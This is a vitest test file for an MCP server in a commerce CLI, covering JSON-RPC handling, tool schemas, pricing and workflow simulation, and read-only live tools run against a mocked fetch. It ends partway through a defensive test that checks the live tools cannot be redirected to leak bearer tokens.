import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { PassThrough, Readable } from 'node:stream';
import {
  type StoredQuote,
  createCheckoutSession,
  evaluatePricing,
  validateProduct,
  validateRuleSet,
  validateWorkflow,
} from '@maetek/kinetik-core';
import { afterEach, describe, expect, it } from 'vitest';
import {
  KINETIK_UI_TAXONOMY,
  MCP_PROTOCOL_VERSION,
  MCP_SERVER_VERSION,
  MCP_TOOLS,
  type McpRuntimeConfig,
  handleMcpRequest,
  handleMcpRequestAsync,
  runCli,
  startMcpStdioServer,
} from '../src';

const cliPackageJson = JSON.parse(
  readFileSync(new URL('../package.json', import.meta.url), 'utf8'),
) as { version: string };

const sampleProduct = {
  id: 'p1',
  tenantId: 't1',
  slug: 'item',
  name: 'Item',
  archetype: 'digital',
  baseCurrency: 'USD',
  active: true,
  inputSchema: { type: 'object', properties: { qty: { type: 'number' } }, required: ['qty'] },
  fulfillmentConfig: { deliveryMethod: 'download' },
};

const sampleRuleSet = {
  id: 'r1',
  tenantId: 't1',
  name: 'Rules',
  version: 1,
  currency: 'USD',
  rules: [
    {
      id: 'base',
      name: 'Base',
      phase: 'base_rate',
      priority: 1,
      enabled: true,
      conditions: { all: [] },
      actions: [
        {
          type: 'add_per_unit',
          code: 'UNIT',
          label: 'Unit',
          fact: 'inputs.qty',
          rateMinor: 1000,
        },
      ],
    },
  ],
};

const sampleWorkflow = {
  id: 'w1',
  tenantId: 't1',
  name: 'WF',
  version: 1,
  initialState: 'Open',
  states: {
    Open: {
      id: 'Open',
      label: 'Open',
      terminal: false,
      uiStepSchema: { stepType: 'collect_inputs' },
      transitions: [{ event: 'FINISH', target: 'Done', allowedActors: ['customer'], effects: [] }],
    },
    Done: {
      id: 'Done',
      label: 'Done',
      terminal: true,
      uiStepSchema: { stepType: 'receipt' },
      transitions: [],
    },
  },
};

function parseToolText(res: ReturnType<typeof handleMcpRequest>) {
  const content = (res?.result as { content: Array<{ text: string }> }).content[0]?.text;
  return JSON.parse(content ?? '{}') as Record<string, unknown>;
}

describe('kinetik mcp server', () => {
  it('reports the real package.json version in MCP initialize and CLI --version', async () => {
    expect(MCP_SERVER_VERSION).toBe(cliPackageJson.version);

    const init = handleMcpRequest({ jsonrpc: '2.0', id: 1, method: 'initialize' });
    expect(init?.result).toMatchObject({
      protocolVersion: MCP_PROTOCOL_VERSION,
      serverInfo: {
        name: '@maetek/kinetik-cli',
        version: cliPackageJson.version,
      },
    });

    let stdout = '';
    const exitCode = await runCli(['--version'], {
      stdout: (chunk) => {
        stdout += chunk;
      },
    });
    expect(exitCode).toBe(0);
    expect(stdout.trim()).toBe(cliPackageJson.version);
  });

  it('handles tools/list, resources/list, resources/read, notifications, and unknown methods', () => {
    // No notification should ever receive a response per JSON-RPC 2.0
    expect(handleMcpRequest({ jsonrpc: '2.0', method: 'notifications/initialized' })).toBeNull();
    expect(
      handleMcpRequest({
        jsonrpc: '2.0',
        method: 'notifications/cancelled',
        params: { requestId: 1 },
      }),
    ).toBeNull();
    expect(handleMcpRequest({ jsonrpc: '2.0', method: 'notifications/custom' })).toBeNull();

    const tools = handleMcpRequest({ jsonrpc: '2.0', id: 2, method: 'tools/list' });
    expect((tools?.result as { tools: unknown[] }).tools).toHaveLength(MCP_TOOLS.length);

    const resources = handleMcpRequest({ jsonrpc: '2.0', id: 3, method: 'resources/list' });
    expect((resources?.result as { resources: unknown[] }).resources).toHaveLength(3);

    const readTokens = handleMcpRequest({
      jsonrpc: '2.0',
      id: 4,
      method: 'resources/read',
      params: { uri: 'kinetik://tokens/w3c' },
    });
    expect(
      (readTokens?.result as { contents: Array<{ mimeType: string }> }).contents[0]?.mimeType,
    ).toBe('application/json');

    const unknown = handleMcpRequest({ jsonrpc: '2.0', id: 5, method: 'does/not-exist' });
    expect(unknown?.error?.code).toBe(-32601);
  });

  it('exposes accurate component props matching real @maetek/kinetik-ui types', () => {
    const configurator = KINETIK_UI_TAXONOMY.find((c) => c.name === 'DynamicProductConfigurator');
    expect(configurator?.keyProps).toContain('onSubmit');
    expect(configurator?.keyProps).not.toContain('onValidationChange');

    const receipt = KINETIK_UI_TAXONOMY.find((c) => c.name === 'QuoteReceiptCard');
    expect(receipt?.keyProps).toContain('locale');
    expect(receipt?.keyProps).toContain('title');
    expect(receipt?.keyProps).not.toContain('currency');

    const orchestrator = KINETIK_UI_TAXONOMY.find((c) => c.name === 'CheckoutOrchestrator');
    expect(orchestrator?.keyProps).toContain('locale');
  });

  it('describes cart, environment, and events shapes in simulation tool schemas', () => {
    const pricing = MCP_TOOLS.find((t) => t.name === 'kinetik_simulate_pricing');
    const pricingProps = pricing?.inputSchema.properties as Record<
      string,
      { properties?: Record<string, unknown>; required?: string[] }
    >;
    expect(pricingProps.cart?.properties).toHaveProperty('inputs');
    expect(pricingProps.cart?.properties).toHaveProperty('metrics');
    expect(pricingProps.cart?.properties).toHaveProperty('quantity');
    expect(pricingProps.environment?.required).toContain('timestamp');
    expect(pricingProps.environment?.properties).toHaveProperty('geofences');

    const workflowTool = MCP_TOOLS.find((t) => t.name === 'kinetik_simulate_workflow');
    const wfProps = workflowTool?.inputSchema.properties as Record<
      string,
      { items?: { properties?: Record<string, unknown>; required?: string[] } }
    >;
    expect(wfProps.events?.items?.required).toEqual(['event', 'actor']);
    expect(wfProps.events?.items?.properties).toHaveProperty('actor');
  });

  it('executes all 7 MCP tools cleanly and preserves optional argument omission', () => {
    const tokensRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 10,
      method: 'tools/call',
      params: { name: 'kinetik_list_tokens', arguments: { prefix: 'color.brand' } },
    });
    expect((parseToolText(tokensRes).tokens as unknown[]).length).toBeGreaterThanOrEqual(4);

    // Omitting optional category returns all 9 components
    const allComps = handleMcpRequest({
      jsonrpc: '2.0',
      id: 110,
      method: 'tools/call',
      params: { name: 'kinetik_list_components', arguments: {} },
    });
    expect((parseToolText(allComps).components as unknown[]).length).toBe(
      KINETIK_UI_TAXONOMY.length,
    );

    const compsRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 11,
      method: 'tools/call',
      params: { name: 'kinetik_list_components', arguments: { category: 'adaptive_primitive' } },
    });
    expect((parseToolText(compsRes).components as unknown[]).length).toBe(5);

    // Omitting optional target returns rules for all 3 targets
    const allRules = handleMcpRequest({
      jsonrpc: '2.0',
      id: 120,
      method: 'tools/call',
      params: { name: 'kinetik_get_archetype_rules', arguments: {} },
    });
    const allRulesObj = parseToolText(allRules).rules as Record<string, unknown>;
    expect(Object.keys(allRulesObj).sort()).toEqual(['desktop', 'mobile', 'web']);

    const rulesRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 12,
      method: 'tools/call',
      params: { name: 'kinetik_get_archetype_rules', arguments: { target: 'mobile' } },
    });
    expect(parseToolText(rulesRes).rules).toHaveProperty('mobile');

    const badScreen = handleMcpRequest({
      jsonrpc: '2.0',
      id: 13,
      method: 'tools/call',
      params: {
        name: 'kinetik_validate_screen',
        arguments: {
          screen: {
            id: 'bad',
            title: 'Bad',
            target: 'desktop',
            patterns: ['floating_action_button'],
          },
        },
      },
    });
    expect((badScreen?.result as { isError?: boolean }).isError).toBe(true);
    expect(parseToolText(badScreen).valid).toBe(false);

    const domainRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 14,
      method: 'tools/call',
      params: {
        name: 'kinetik_validate_domain',
        arguments: {
          kind: 'config',
          document: { name: 'demo' },
        },
      },
    });
    expect(parseToolText(domainRes).valid).toBe(true);

    const pricingRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 15,
      method: 'tools/call',
      params: {
        name: 'kinetik_simulate_pricing',
        arguments: { product: sampleProduct, ruleSet: sampleRuleSet, cart: { inputs: { qty: 2 } } },
      },
    });
    expect((parseToolText(pricingRes).quote as { totalMinor: number }).totalMinor).toBe(2000);

    const wfRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 16,
      method: 'tools/call',
      params: {
        name: 'kinetik_simulate_workflow',
        arguments: {
          product: sampleProduct,
          ruleSet: sampleRuleSet,
          cart: { inputs: { qty: 2 } },
          workflow: sampleWorkflow,
          events: [{ event: 'FINISH', actor: { id: 'u1', role: 'customer' } }],
        },
      },
    });
    expect((parseToolText(wfRes).workflowRun as { finalState: string }).finalState).toBe('Done');
  });

  it('rejects bad tool arguments with isError: true and clear messages', () => {
    const badTarget = handleMcpRequest({
      jsonrpc: '2.0',
      id: 20,
      method: 'tools/call',
      params: { name: 'kinetik_get_archetype_rules', arguments: { target: 'watch' } },
    });
    expect((badTarget?.result as { isError?: boolean }).isError).toBe(true);
    const badTargetMsg = String(parseToolText(badTarget).error);
    expect(badTargetMsg).toContain('web');
    expect(badTargetMsg).toContain('desktop');
    expect(badTargetMsg).toContain('mobile');

    const badCategory = handleMcpRequest({
      jsonrpc: '2.0',
      id: 21,
      method: 'tools/call',
      params: { name: 'kinetik_list_components', arguments: { category: 'nope' } },
    });
    expect((badCategory?.result as { isError?: boolean }).isError).toBe(true);
    const badCatMsg = String(parseToolText(badCategory).error);
    expect(badCatMsg).toContain('provider');
    expect(badCatMsg).toContain('adaptive_primitive');
    expect(badCatMsg).toContain('commerce_component');

    const missingWorkflow = handleMcpRequest({
      jsonrpc: '2.0',
      id: 22,
      method: 'tools/call',
      params: {
        name: 'kinetik_simulate_workflow',
        arguments: { product: sampleProduct, ruleSet: sampleRuleSet, cart: { inputs: { qty: 2 } } },
      },
    });
    expect((missingWorkflow?.result as { isError?: boolean }).isError).toBe(true);
    expect(String(parseToolText(missingWorkflow).error)).toContain('workflow');

    const badArgsContainer = handleMcpRequest({
      jsonrpc: '2.0',
      id: 23,
      method: 'tools/call',
      params: { name: 'kinetik_list_tokens', arguments: 'not-an-object' },
    });
    expect(badArgsContainer?.error?.code).toBe(-32602);
  });

  it('survives malformed JSON, non-object JSON values, and notifications over stdio', async () => {
    const input = Readable.from([
      `${JSON.stringify({ jsonrpc: '2.0', method: 'notifications/cancelled', params: { requestId: 9 } })}\n`,
      'null\n',
      '42\n',
      '"hello"\n',
      '[]\n',
      '{bad json}\n',
      `${JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'ping' })}\n`,
    ]);
    const output = new PassThrough();
    let collected = '';
    output.on('data', (chunk: Buffer) => {
      collected += chunk.toString('utf8');
    });

    await startMcpStdioServer({ input, output });
    output.end();

    const lines = collected.trim().split('\n');
    // 4 Invalid Requests + 1 Parse error + 1 ping response (notification emits nothing)
    expect(lines).toHaveLength(6);
    expect(JSON.parse(lines[0] ?? '{}').error.code).toBe(-32600);
    expect(JSON.parse(lines[1] ?? '{}').error.code).toBe(-32600);
    expect(JSON.parse(lines[2] ?? '{}').error.code).toBe(-32600);
    expect(JSON.parse(lines[3] ?? '{}').error.code).toBe(-32600);
    expect(JSON.parse(lines[4] ?? '{}').error.code).toBe(-32700);
    expect(JSON.parse(lines[5] ?? '{}')).toEqual({ jsonrpc: '2.0', id: 1, result: {} });
  });

  const tempDirs: string[] = [];
  function makeTempDir(): string {
    const dir = mkdtempSync(path.join(tmpdir(), 'kinetik-mcp-test-'));
    tempDirs.push(dir);
    return dir;
  }

  afterEach(() => {
    while (tempDirs.length > 0) {
      const dir = tempDirs.pop();
      if (dir) {
        rmSync(dir, { recursive: true, force: true });
      }
    }
  });

  it('accepts *Path file inputs for validate and simulate MCP tools', () => {
    const dir = makeTempDir();
    const productPath = path.join(dir, 'product.json');
    const ruleSetPath = path.join(dir, 'ruleset.json');
    const candidateRuleSetPath = path.join(dir, 'candidate-ruleset.json');
    const workflowPath = path.join(dir, 'workflow.json');
    const screenPath = path.join(dir, 'screen.json');
    const scenariosPath = path.join(dir, 'scenarios.json');
    const sessionPath = path.join(dir, 'session.json');
    const quotePath = path.join(dir, 'quote.json');

    const candidateRuleSet = {
      ...sampleRuleSet,
      version: 2,
      rules: [
        {
          ...sampleRuleSet.rules[0],
          actions: [
            {
              type: 'add_per_unit',
              code: 'UNIT',
              label: 'Unit',
              fact: 'inputs.qty',
              rateMinor: 1500,
            },
          ],
        },
      ],
    };

    const validScreen = {
      id: 'checkout-web',
      title: 'Checkout',
      target: 'web',
      patterns: ['progressive_disclosure', 'responsive_breakpoints'],
      components: ['DynamicProductConfigurator', 'QuoteReceiptCard'],
    };

    const scenarios = [
      { id: 'one', cart: { quantity: 1, inputs: { qty: 1 } }, expectEligible: true },
      { id: 'two', cart: { quantity: 1, inputs: { qty: 3 } }, expectEligible: true },
    ];

    const validatedProduct = validateProduct(sampleProduct);
    const validatedRuleSet = validateRuleSet(sampleRuleSet);
    const validatedWorkflow = validateWorkflow(sampleWorkflow);
    const cart = { quantity: 1, inputs: { qty: 2 } };
    const env = { timestamp: '2026-12-24T12:00:00.000Z' };
    const quoteResult = evaluatePricing(validatedProduct, cart, env, validatedRuleSet);
    const storedQuote: StoredQuote = {
      id: 'qt_path_1',
      tenantId: 't1',
      productId: validatedProduct.id,
      productSlug: validatedProduct.slug,
      ruleSetId: validatedRuleSet.id,
      ruleSetVersion: validatedRuleSet.version,
      cartContext: cart,
      environmentContext: env,
      result: quoteResult,
      createdAt: env.timestamp,
      expiresAt: '2026-12-24T12:15:00.000Z',
    };
    const { session } = createCheckoutSession(validatedWorkflow, {
      id: 'sess_path_1',
      productId: validatedProduct.id,
      quoteId: storedQuote.id,
      timestamp: env.timestamp,
    });

    writeFileSync(productPath, JSON.stringify(sampleProduct));
    writeFileSync(ruleSetPath, JSON.stringify(sampleRuleSet));
    writeFileSync(candidateRuleSetPath, JSON.stringify(candidateRuleSet));
    writeFileSync(workflowPath, JSON.stringify(sampleWorkflow));
    writeFileSync(screenPath, JSON.stringify(validScreen));
    writeFileSync(scenariosPath, JSON.stringify(scenarios));
    writeFileSync(sessionPath, JSON.stringify(session));
    writeFileSync(quotePath, JSON.stringify(storedQuote));

    const validateDomainRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 30,
      method: 'tools/call',
      params: {
        name: 'kinetik_validate_domain',
        arguments: { kind: 'product', documentPath: productPath },
      },
    });
    expect((validateDomainRes?.result as { isError?: boolean }).isError).toBeUndefined();
    expect(parseToolText(validateDomainRes).valid).toBe(true);

    const validateScreenRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 31,
      method: 'tools/call',
      params: {
        name: 'kinetik_validate_screen',
        arguments: { screenPath },
      },
    });
    expect((validateScreenRes?.result as { isError?: boolean }).isError).toBeUndefined();
    expect(parseToolText(validateScreenRes).valid).toBe(true);

    const simPricingRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 32,
      method: 'tools/call',
      params: {
        name: 'kinetik_simulate_pricing',
        arguments: {
          productPath,
          ruleSetPath,
          cart: { inputs: { qty: 3 } },
        },
      },
    });
    expect((parseToolText(simPricingRes).quote as { totalMinor: number }).totalMinor).toBe(3000);

    const simWorkflowRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 33,
      method: 'tools/call',
      params: {
        name: 'kinetik_simulate_workflow',
        arguments: {
          productPath,
          ruleSetPath,
          workflowPath,
          cart: { inputs: { qty: 2 } },
          events: [{ event: 'FINISH', actor: { id: 'u1', role: 'customer' } }],
        },
      },
    });
    expect((parseToolText(simWorkflowRes).workflowRun as { finalState: string }).finalState).toBe(
      'Done',
    );

    const invRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 34,
      method: 'tools/call',
      params: {
        name: 'kinetik_check_rule_invariants',
        arguments: {
          productPath,
          ruleSetPath,
          scenariosPath,
        },
      },
    });
    expect((parseToolText(invRes).invariants as { ok: boolean }).ok).toBe(true);

    const replayRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 35,
      method: 'tools/call',
      params: {
        name: 'kinetik_replay_pricing',
        arguments: {
          sessionPath,
          quotePath,
          productPath,
          pinnedRuleSetPath: ruleSetPath,
          candidateRuleSetPath,
        },
      },
    });
    const replayPayload = parseToolText(replayRes).replay as {
      initialQuote: { deterministicMatch: boolean };
      candidateComparison: { initialQuote: { deltaMinor: number } };
    };
    expect(replayPayload.initialQuote.deterministicMatch).toBe(true);
    expect(replayPayload.candidateComparison.initialQuote.deltaMinor).toBe(1000);
  });

  it('omits full traces and lineItems by default on passing kinetik_check_rule_invariants scenarios while preserving rejections and supporting includeLineItems/includeTraces', () => {
    const toolDef = MCP_TOOLS.find((t) => t.name === 'kinetik_check_rule_invariants');
    expect(
      (toolDef?.inputSchema.properties as Record<string, unknown>)?.includeLineItems,
    ).toBeDefined();

    const eligibilityRuleSet = {
      ...sampleRuleSet,
      rules: [
        {
          id: 'min_qty',
          name: 'Minimum Quantity',
          phase: 'eligibility',
          priority: 1,
          enabled: true,
          conditions: { all: [{ fact: 'inputs.qty', operator: 'lt', value: 1 }] },
          actions: [{ type: 'reject', code: 'MIN_QTY', message: 'Minimum quantity is 1' }],
        },
        ...sampleRuleSet.rules,
      ],
    };

    const defaultInvRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 40,
      method: 'tools/call',
      params: {
        name: 'kinetik_check_rule_invariants',
        arguments: {
          product: sampleProduct,
          ruleSet: eligibilityRuleSet,
          scenarios: [
            { id: 'pass_1', cart: { inputs: { qty: 2 } }, expectEligible: true },
            { id: 'pass_rejected', cart: { inputs: { qty: 0 } }, expectEligible: false },
          ],
        },
      },
    });
    const defaultInv = parseToolText(defaultInvRes).invariants as {
      ok: boolean;
      results: Array<{ scenarioId: string; result: Record<string, unknown> }>;
    };
    expect(defaultInv.ok).toBe(true);
    const pass1 = defaultInv.results.find((r) => r.scenarioId === 'pass_1')?.result;
    expect(pass1).toEqual({
      eligible: true,
      currency: 'USD',
      subtotalMinor: 2000,
      totalMinor: 2000,
      lineItemCount: 1,
    });
    expect(pass1?.lineItems).toBeUndefined();
    expect(pass1?.trace).toBeUndefined();

    const passRejected = defaultInv.results.find((r) => r.scenarioId === 'pass_rejected')?.result;
    expect(passRejected?.eligible).toBe(false);
    expect(passRejected?.lineItems).toBeUndefined();
    expect(passRejected?.trace).toBeUndefined();
    expect(passRejected?.lineItemCount).toBe(0);
    expect((passRejected?.rejections as Array<{ code: string }>)[0]?.code).toBe('MIN_QTY');

    const withTracesOnlyRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 41,
      method: 'tools/call',
      params: {
        name: 'kinetik_check_rule_invariants',
        arguments: {
          product: sampleProduct,
          ruleSet: sampleRuleSet,
          scenarios: [{ id: 'pass_1', cart: { inputs: { qty: 2 } }, expectEligible: true }],
          includeTraces: true,
        },
      },
    });
    const withTracesOnly = parseToolText(withTracesOnlyRes).invariants as {
      results: Array<{ scenarioId: string; result: Record<string, unknown> }>;
    };
    expect(Array.isArray(withTracesOnly.results[0]?.result.trace)).toBe(true);
    expect((withTracesOnly.results[0]?.result.trace as unknown[]).length).toBeGreaterThan(0);
    expect(withTracesOnly.results[0]?.result.lineItems).toBeUndefined();
    expect(withTracesOnly.results[0]?.result.lineItemCount).toBe(1);

    const withLineItemsOnlyRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 415,
      method: 'tools/call',
      params: {
        name: 'kinetik_check_rule_invariants',
        arguments: {
          product: sampleProduct,
          ruleSet: sampleRuleSet,
          scenarios: [{ id: 'pass_1', cart: { inputs: { qty: 2 } }, expectEligible: true }],
          includeLineItems: true,
        },
      },
    });
    const withLineItemsOnly = parseToolText(withLineItemsOnlyRes).invariants as {
      results: Array<{ scenarioId: string; result: Record<string, unknown> }>;
    };
    expect(Array.isArray(withLineItemsOnly.results[0]?.result.lineItems)).toBe(true);
    expect(withLineItemsOnly.results[0]?.result.lineItems as unknown[]).toHaveLength(1);
    expect(withLineItemsOnly.results[0]?.result.trace).toBeUndefined();

    const mixedInvRes = handleMcpRequest({
      jsonrpc: '2.0',
      id: 42,
      method: 'tools/call',
      params: {
        name: 'kinetik_check_rule_invariants',
        arguments: {
          product: sampleProduct,
          ruleSet: sampleRuleSet,
          scenarios: [
            { id: 'pass_scenario', cart: { inputs: { qty: 1 } }, maxTotalMinor: 5000 },
            { id: 'fail_scenario', cart: { inputs: { qty: 3 } }, maxTotalMinor: 1000 },
          ],
        },
      },
    });
    expect((mixedInvRes?.result as { isError?: boolean }).isError).toBe(true);
    const mixedInv = parseToolText(mixedInvRes).invariants as {
      ok: boolean;
      results: Array<{ scenarioId: string; result: Record<string, unknown> }>;
    };
    expect(mixedInv.ok).toBe(false);
    const passEntry = mixedInv.results.find((r) => r.scenarioId === 'pass_scenario');
    const failEntry = mixedInv.results.find((r) => r.scenarioId === 'fail_scenario');
    expect(passEntry?.result.trace).toBeUndefined();
    expect(passEntry?.result.lineItems).toBeUndefined();
    expect(passEntry?.result.lineItemCount).toBe(1);
    expect(Array.isArray(failEntry?.result.trace)).toBe(true);
    expect((failEntry?.result.trace as unknown[]).length).toBeGreaterThan(0);
    expect(Array.isArray(failEntry?.result.lineItems)).toBe(true);
    expect(failEntry?.result.lineItems as unknown[]).toHaveLength(1);

    // Workflow quote output also omits trace by default and includes it when includeTraces: true
    const wfDefault = handleMcpRequest({
      jsonrpc: '2.0',
      id: 43,
      method: 'tools/call',
      params: {
        name: 'kinetik_simulate_workflow',
        arguments: {
          product: sampleProduct,
          ruleSet: sampleRuleSet,
          cart: { inputs: { qty: 2 } },
          workflow: sampleWorkflow,
          events: [{ event: 'FINISH', actor: { id: 'u1', role: 'customer' } }],
        },
      },
    });
    expect((parseToolText(wfDefault).quote as Record<string, unknown>).trace).toBeUndefined();

    const wfWithTraces = handleMcpRequest({
      jsonrpc: '2.0',
      id: 44,
      method: 'tools/call',
      params: {
        name: 'kinetik_simulate_workflow',
        arguments: {
          product: sampleProduct,
          ruleSet: sampleRuleSet,
          cart: { inputs: { qty: 2 } },
          workflow: sampleWorkflow,
          events: [{ event: 'FINISH', actor: { id: 'u1', role: 'customer' } }],
          includeTraces: true,
        },
      },
    });
    expect(Array.isArray((parseToolText(wfWithTraces).quote as { trace?: unknown[] }).trace)).toBe(
      true,
    );
  });

  it('lists all 13 MCP tools (9 design-time + 4 read-only live tools)', () => {
    expect(MCP_TOOLS).toHaveLength(13);
    const listRes = handleMcpRequest({ jsonrpc: '2.0', id: 50, method: 'tools/list' });
    const toolNames = (listRes?.result as { tools: Array<{ name: string }> }).tools.map(
      (t) => t.name,
    );
    expect(toolNames).toEqual([
      'kinetik_list_tokens',
      'kinetik_list_components',
      'kinetik_get_archetype_rules',
      'kinetik_validate_screen',
      'kinetik_validate_domain',
      'kinetik_simulate_pricing',
      'kinetik_simulate_workflow',
      'kinetik_replay_pricing',
      'kinetik_check_rule_invariants',
      'kinetik_live_list_sessions',
      'kinetik_live_get_session',
      'kinetik_live_get_session_audit',
      'kinetik_live_reconcile_preview',
    ]);
  });

  it('returns clear isError configuration message when live MCP tool is called without apiUrl', async () => {
    const res = await handleMcpRequestAsync({
      jsonrpc: '2.0',
      id: 60,
      method: 'tools/call',
      params: {
        name: 'kinetik_live_get_session',
        arguments: { sessionId: 'sess_missing_url' },
      },
    });
    expect((res?.result as { isError?: boolean }).isError).toBe(true);
    const payload = parseToolText(res);
    expect(payload.ok).toBe(false);
    expect(String(payload.error)).toMatch(/--api-url|KINETIK_API_URL|apiUrl/);

    // Also ensure stdio server returns isError: true rather than crashing when unconfigured
    const input = Readable.from([
      `${JSON.stringify({
        jsonrpc: '2.0',
        id: 61,
        method: 'tools/call',
        params: { name: 'kinetik_live_get_session', arguments: { sessionId: 'sess_missing_url' } },
      })}\n`,
      `${JSON.stringify({ jsonrpc: '2.0', id: 62, method: 'ping' })}\n`,
    ]);
    const output = new PassThrough();
    let collected = '';
    output.on('data', (chunk: Buffer) => {
      collected += chunk.toString('utf8');
    });

    await startMcpStdioServer({ input, output });
    output.end();

    const lines = collected.trim().split('\n');
    expect(lines).toHaveLength(2);
    const first = JSON.parse(lines[0] ?? '{}') as { result?: { isError?: boolean } };
    expect(first.result?.isError).toBe(true);
    expect(JSON.parse(lines[1] ?? '{}')).toEqual({ jsonrpc: '2.0', id: 62, result: {} });
  });

  it('executes all 4 read-only live tools via mock fetchImpl and forces dryRun: true on kinetik_live_reconcile_preview', async () => {
    const recordedCalls: Array<{ url: string; method: string; headers: Headers; body?: string }> =
      [];

    const mockFetch: typeof globalThis.fetch = async (input, init) => {
      const url =
        typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url;
      const method = init?.method ?? 'GET';
      const headers = new Headers(init?.headers);
      const body = typeof init?.body === 'string' ? init.body : undefined;
      recordedCalls.push({ url, method, headers, body });

      const parsedUrl = new URL(url);
      if (method === 'GET' && parsedUrl.pathname === '/v1/checkout/sessions') {
        return new Response(
          JSON.stringify({
            ok: true,
            data: {
              sessions: [{ id: 'sess_1', currentState: 'Open' }],
              nextCursor: 'cur_2',
            },
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } },
        );
      }
      if (method === 'GET' && parsedUrl.pathname === '/v1/checkout/sessions/sess_1') {
        return new Response(
          JSON.stringify({
            ok: true,
            data: {
              session: { id: 'sess_1', currentState: 'Open', paymentIntents: [] },
              currentStep: { stepType: 'collect_inputs' },
              availableTransitions: [],
              pendingPayment: null,
              quoteSummary: {
                id: 'qt_1',
                productSlug: 'item',
                inputs: { qty: 2 },
                subtotalMinor: 2000,
                totalMinor: 2000,
                currency: 'USD',
              },
            },
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } },
        );
      }
      if (method === 'GET' && parsedUrl.pathname === '/v1/checkout/sessions/sess_1/audit') {
        return new Response(
          JSON.stringify({
            ok: true,
            data: {
              audit: {
                sessionId: 'sess_1',
                quoteId: 'qt_1',
                integrity: { canonicalDigest: 'sha256_abc123' },
              },
            },
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } },
        );
      }
      if (method === 'GET' && parsedUrl.pathname === '/v1/admin/reconciliation') {
        return new Response(
          JSON.stringify({
            ok: true,
            data: {
              report: {
                tenantId: 't1',
                dryRun: true,
                evaluatedAt: '2026-12-24T12:00:00.000Z',
                summary: {
                  scannedPendingCount: 1,
                  resumedCount: 0,
                  manualInterventionCount: 0,
                  expiringHoldCount: 0,
                  shortfallCount: 0,
                },
                pendingTransitions: [],
                expiringHolds: [],
                shortfalls: [],
              },
            },
          }),
          { status: 200, headers: { 'Content-Type': 'application/json' } },
        );
      }
      return new Response(
        JSON.stringify({ ok: false, error: { code: 'NOT_FOUND', message: 'Not found' } }),
        { status: 404, headers: { 'Content-Type': 'application/json' } },
      );
    };

    const runtimeConfig: McpRuntimeConfig = {
      apiUrl: 'https://api.kinetik.test',
      token: 'tok_live_readonly',
      tenantId: 't1',
      fetchImpl: mockFetch,
    };

    const listRes = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 70,
        method: 'tools/call',
        params: {
          name: 'kinetik_live_list_sessions',
          arguments: { status: 'active', state: 'Open', limit: 5 },
        },
      },
      runtimeConfig,
    );
    expect((listRes?.result as { isError?: boolean }).isError).toBeUndefined();
    const listPayload = parseToolText(listRes);
    expect(listPayload.nextCursor).toBe('cur_2');
    expect((listPayload.sessions as Array<{ id: string }>)[0]?.id).toBe('sess_1');

    const getRes = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 71,
        method: 'tools/call',
        params: {
          name: 'kinetik_live_get_session',
          arguments: { sessionId: 'sess_1' },
        },
      },
      runtimeConfig,
    );
    expect((getRes?.result as { isError?: boolean }).isError).toBeUndefined();
    expect((parseToolText(getRes).session as { id: string }).id).toBe('sess_1');

    const auditRes = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 72,
        method: 'tools/call',
        params: {
          name: 'kinetik_live_get_session_audit',
          arguments: { sessionId: 'sess_1' },
        },
      },
      runtimeConfig,
    );
    expect((auditRes?.result as { isError?: boolean }).isError).toBeUndefined();
    expect(
      (
        parseToolText(auditRes).audit as {
          integrity: { canonicalDigest: string };
        }
      ).integrity.canonicalDigest,
    ).toBe('sha256_abc123');

    // dryRun is no longer accepted on kinetik_live_reconcile_preview (read-only GET endpoint)
    const rejectDryRunRes = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 729,
        method: 'tools/call',
        params: {
          name: 'kinetik_live_reconcile_preview',
          arguments: { dryRun: false, limit: 10, holdWarningHours: 12 },
        },
      },
      runtimeConfig,
    );
    expect((rejectDryRunRes?.result as { isError?: boolean }).isError).toBe(true);

    const reconcileRes = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 73,
        method: 'tools/call',
        params: {
          name: 'kinetik_live_reconcile_preview',
          arguments: { limit: 10, holdWarningHours: 12 },
        },
      },
      runtimeConfig,
    );
    expect((reconcileRes?.result as { isError?: boolean }).isError).toBeUndefined();
    const reconcilePayload = parseToolText(reconcileRes);
    expect((reconcilePayload.report as { dryRun: boolean }).dryRun).toBe(true);

    const reconcileCall = recordedCalls[3];
    expect(reconcileCall?.method).toBe('GET');
    const reconcileUrl = new URL(reconcileCall?.url ?? 'http://invalid');
    expect(reconcileUrl.pathname).toBe('/v1/admin/reconciliation');
    expect(reconcileUrl.searchParams.get('limit')).toBe('10');
    expect(reconcileUrl.searchParams.get('holdWarningHours')).toBe('12');
    expect(reconcileCall?.headers.get('authorization')).toBe('Bearer tok_live_readonly');
    expect(reconcileCall?.body).toBeUndefined();

    // Security: live tool schemas must not accept per-call apiUrl overrides that could leak bearer tokens
    for (const tool of MCP_TOOLS.filter((t) => t.name.startsWith('kinetik_live_'))) {
      expect(tool.inputSchema.properties).not.toHaveProperty('apiUrl');
    }

    const callCountBeforeExfilAttempt = recordedCalls.length;
    const exfilGetRes = await handleMcpRequestAsync(
      {
        jsonrpc: '2.0',
        id: 74,
        method: 'tools/call',
        params: {
          name: 'kinetik_live_get_session',
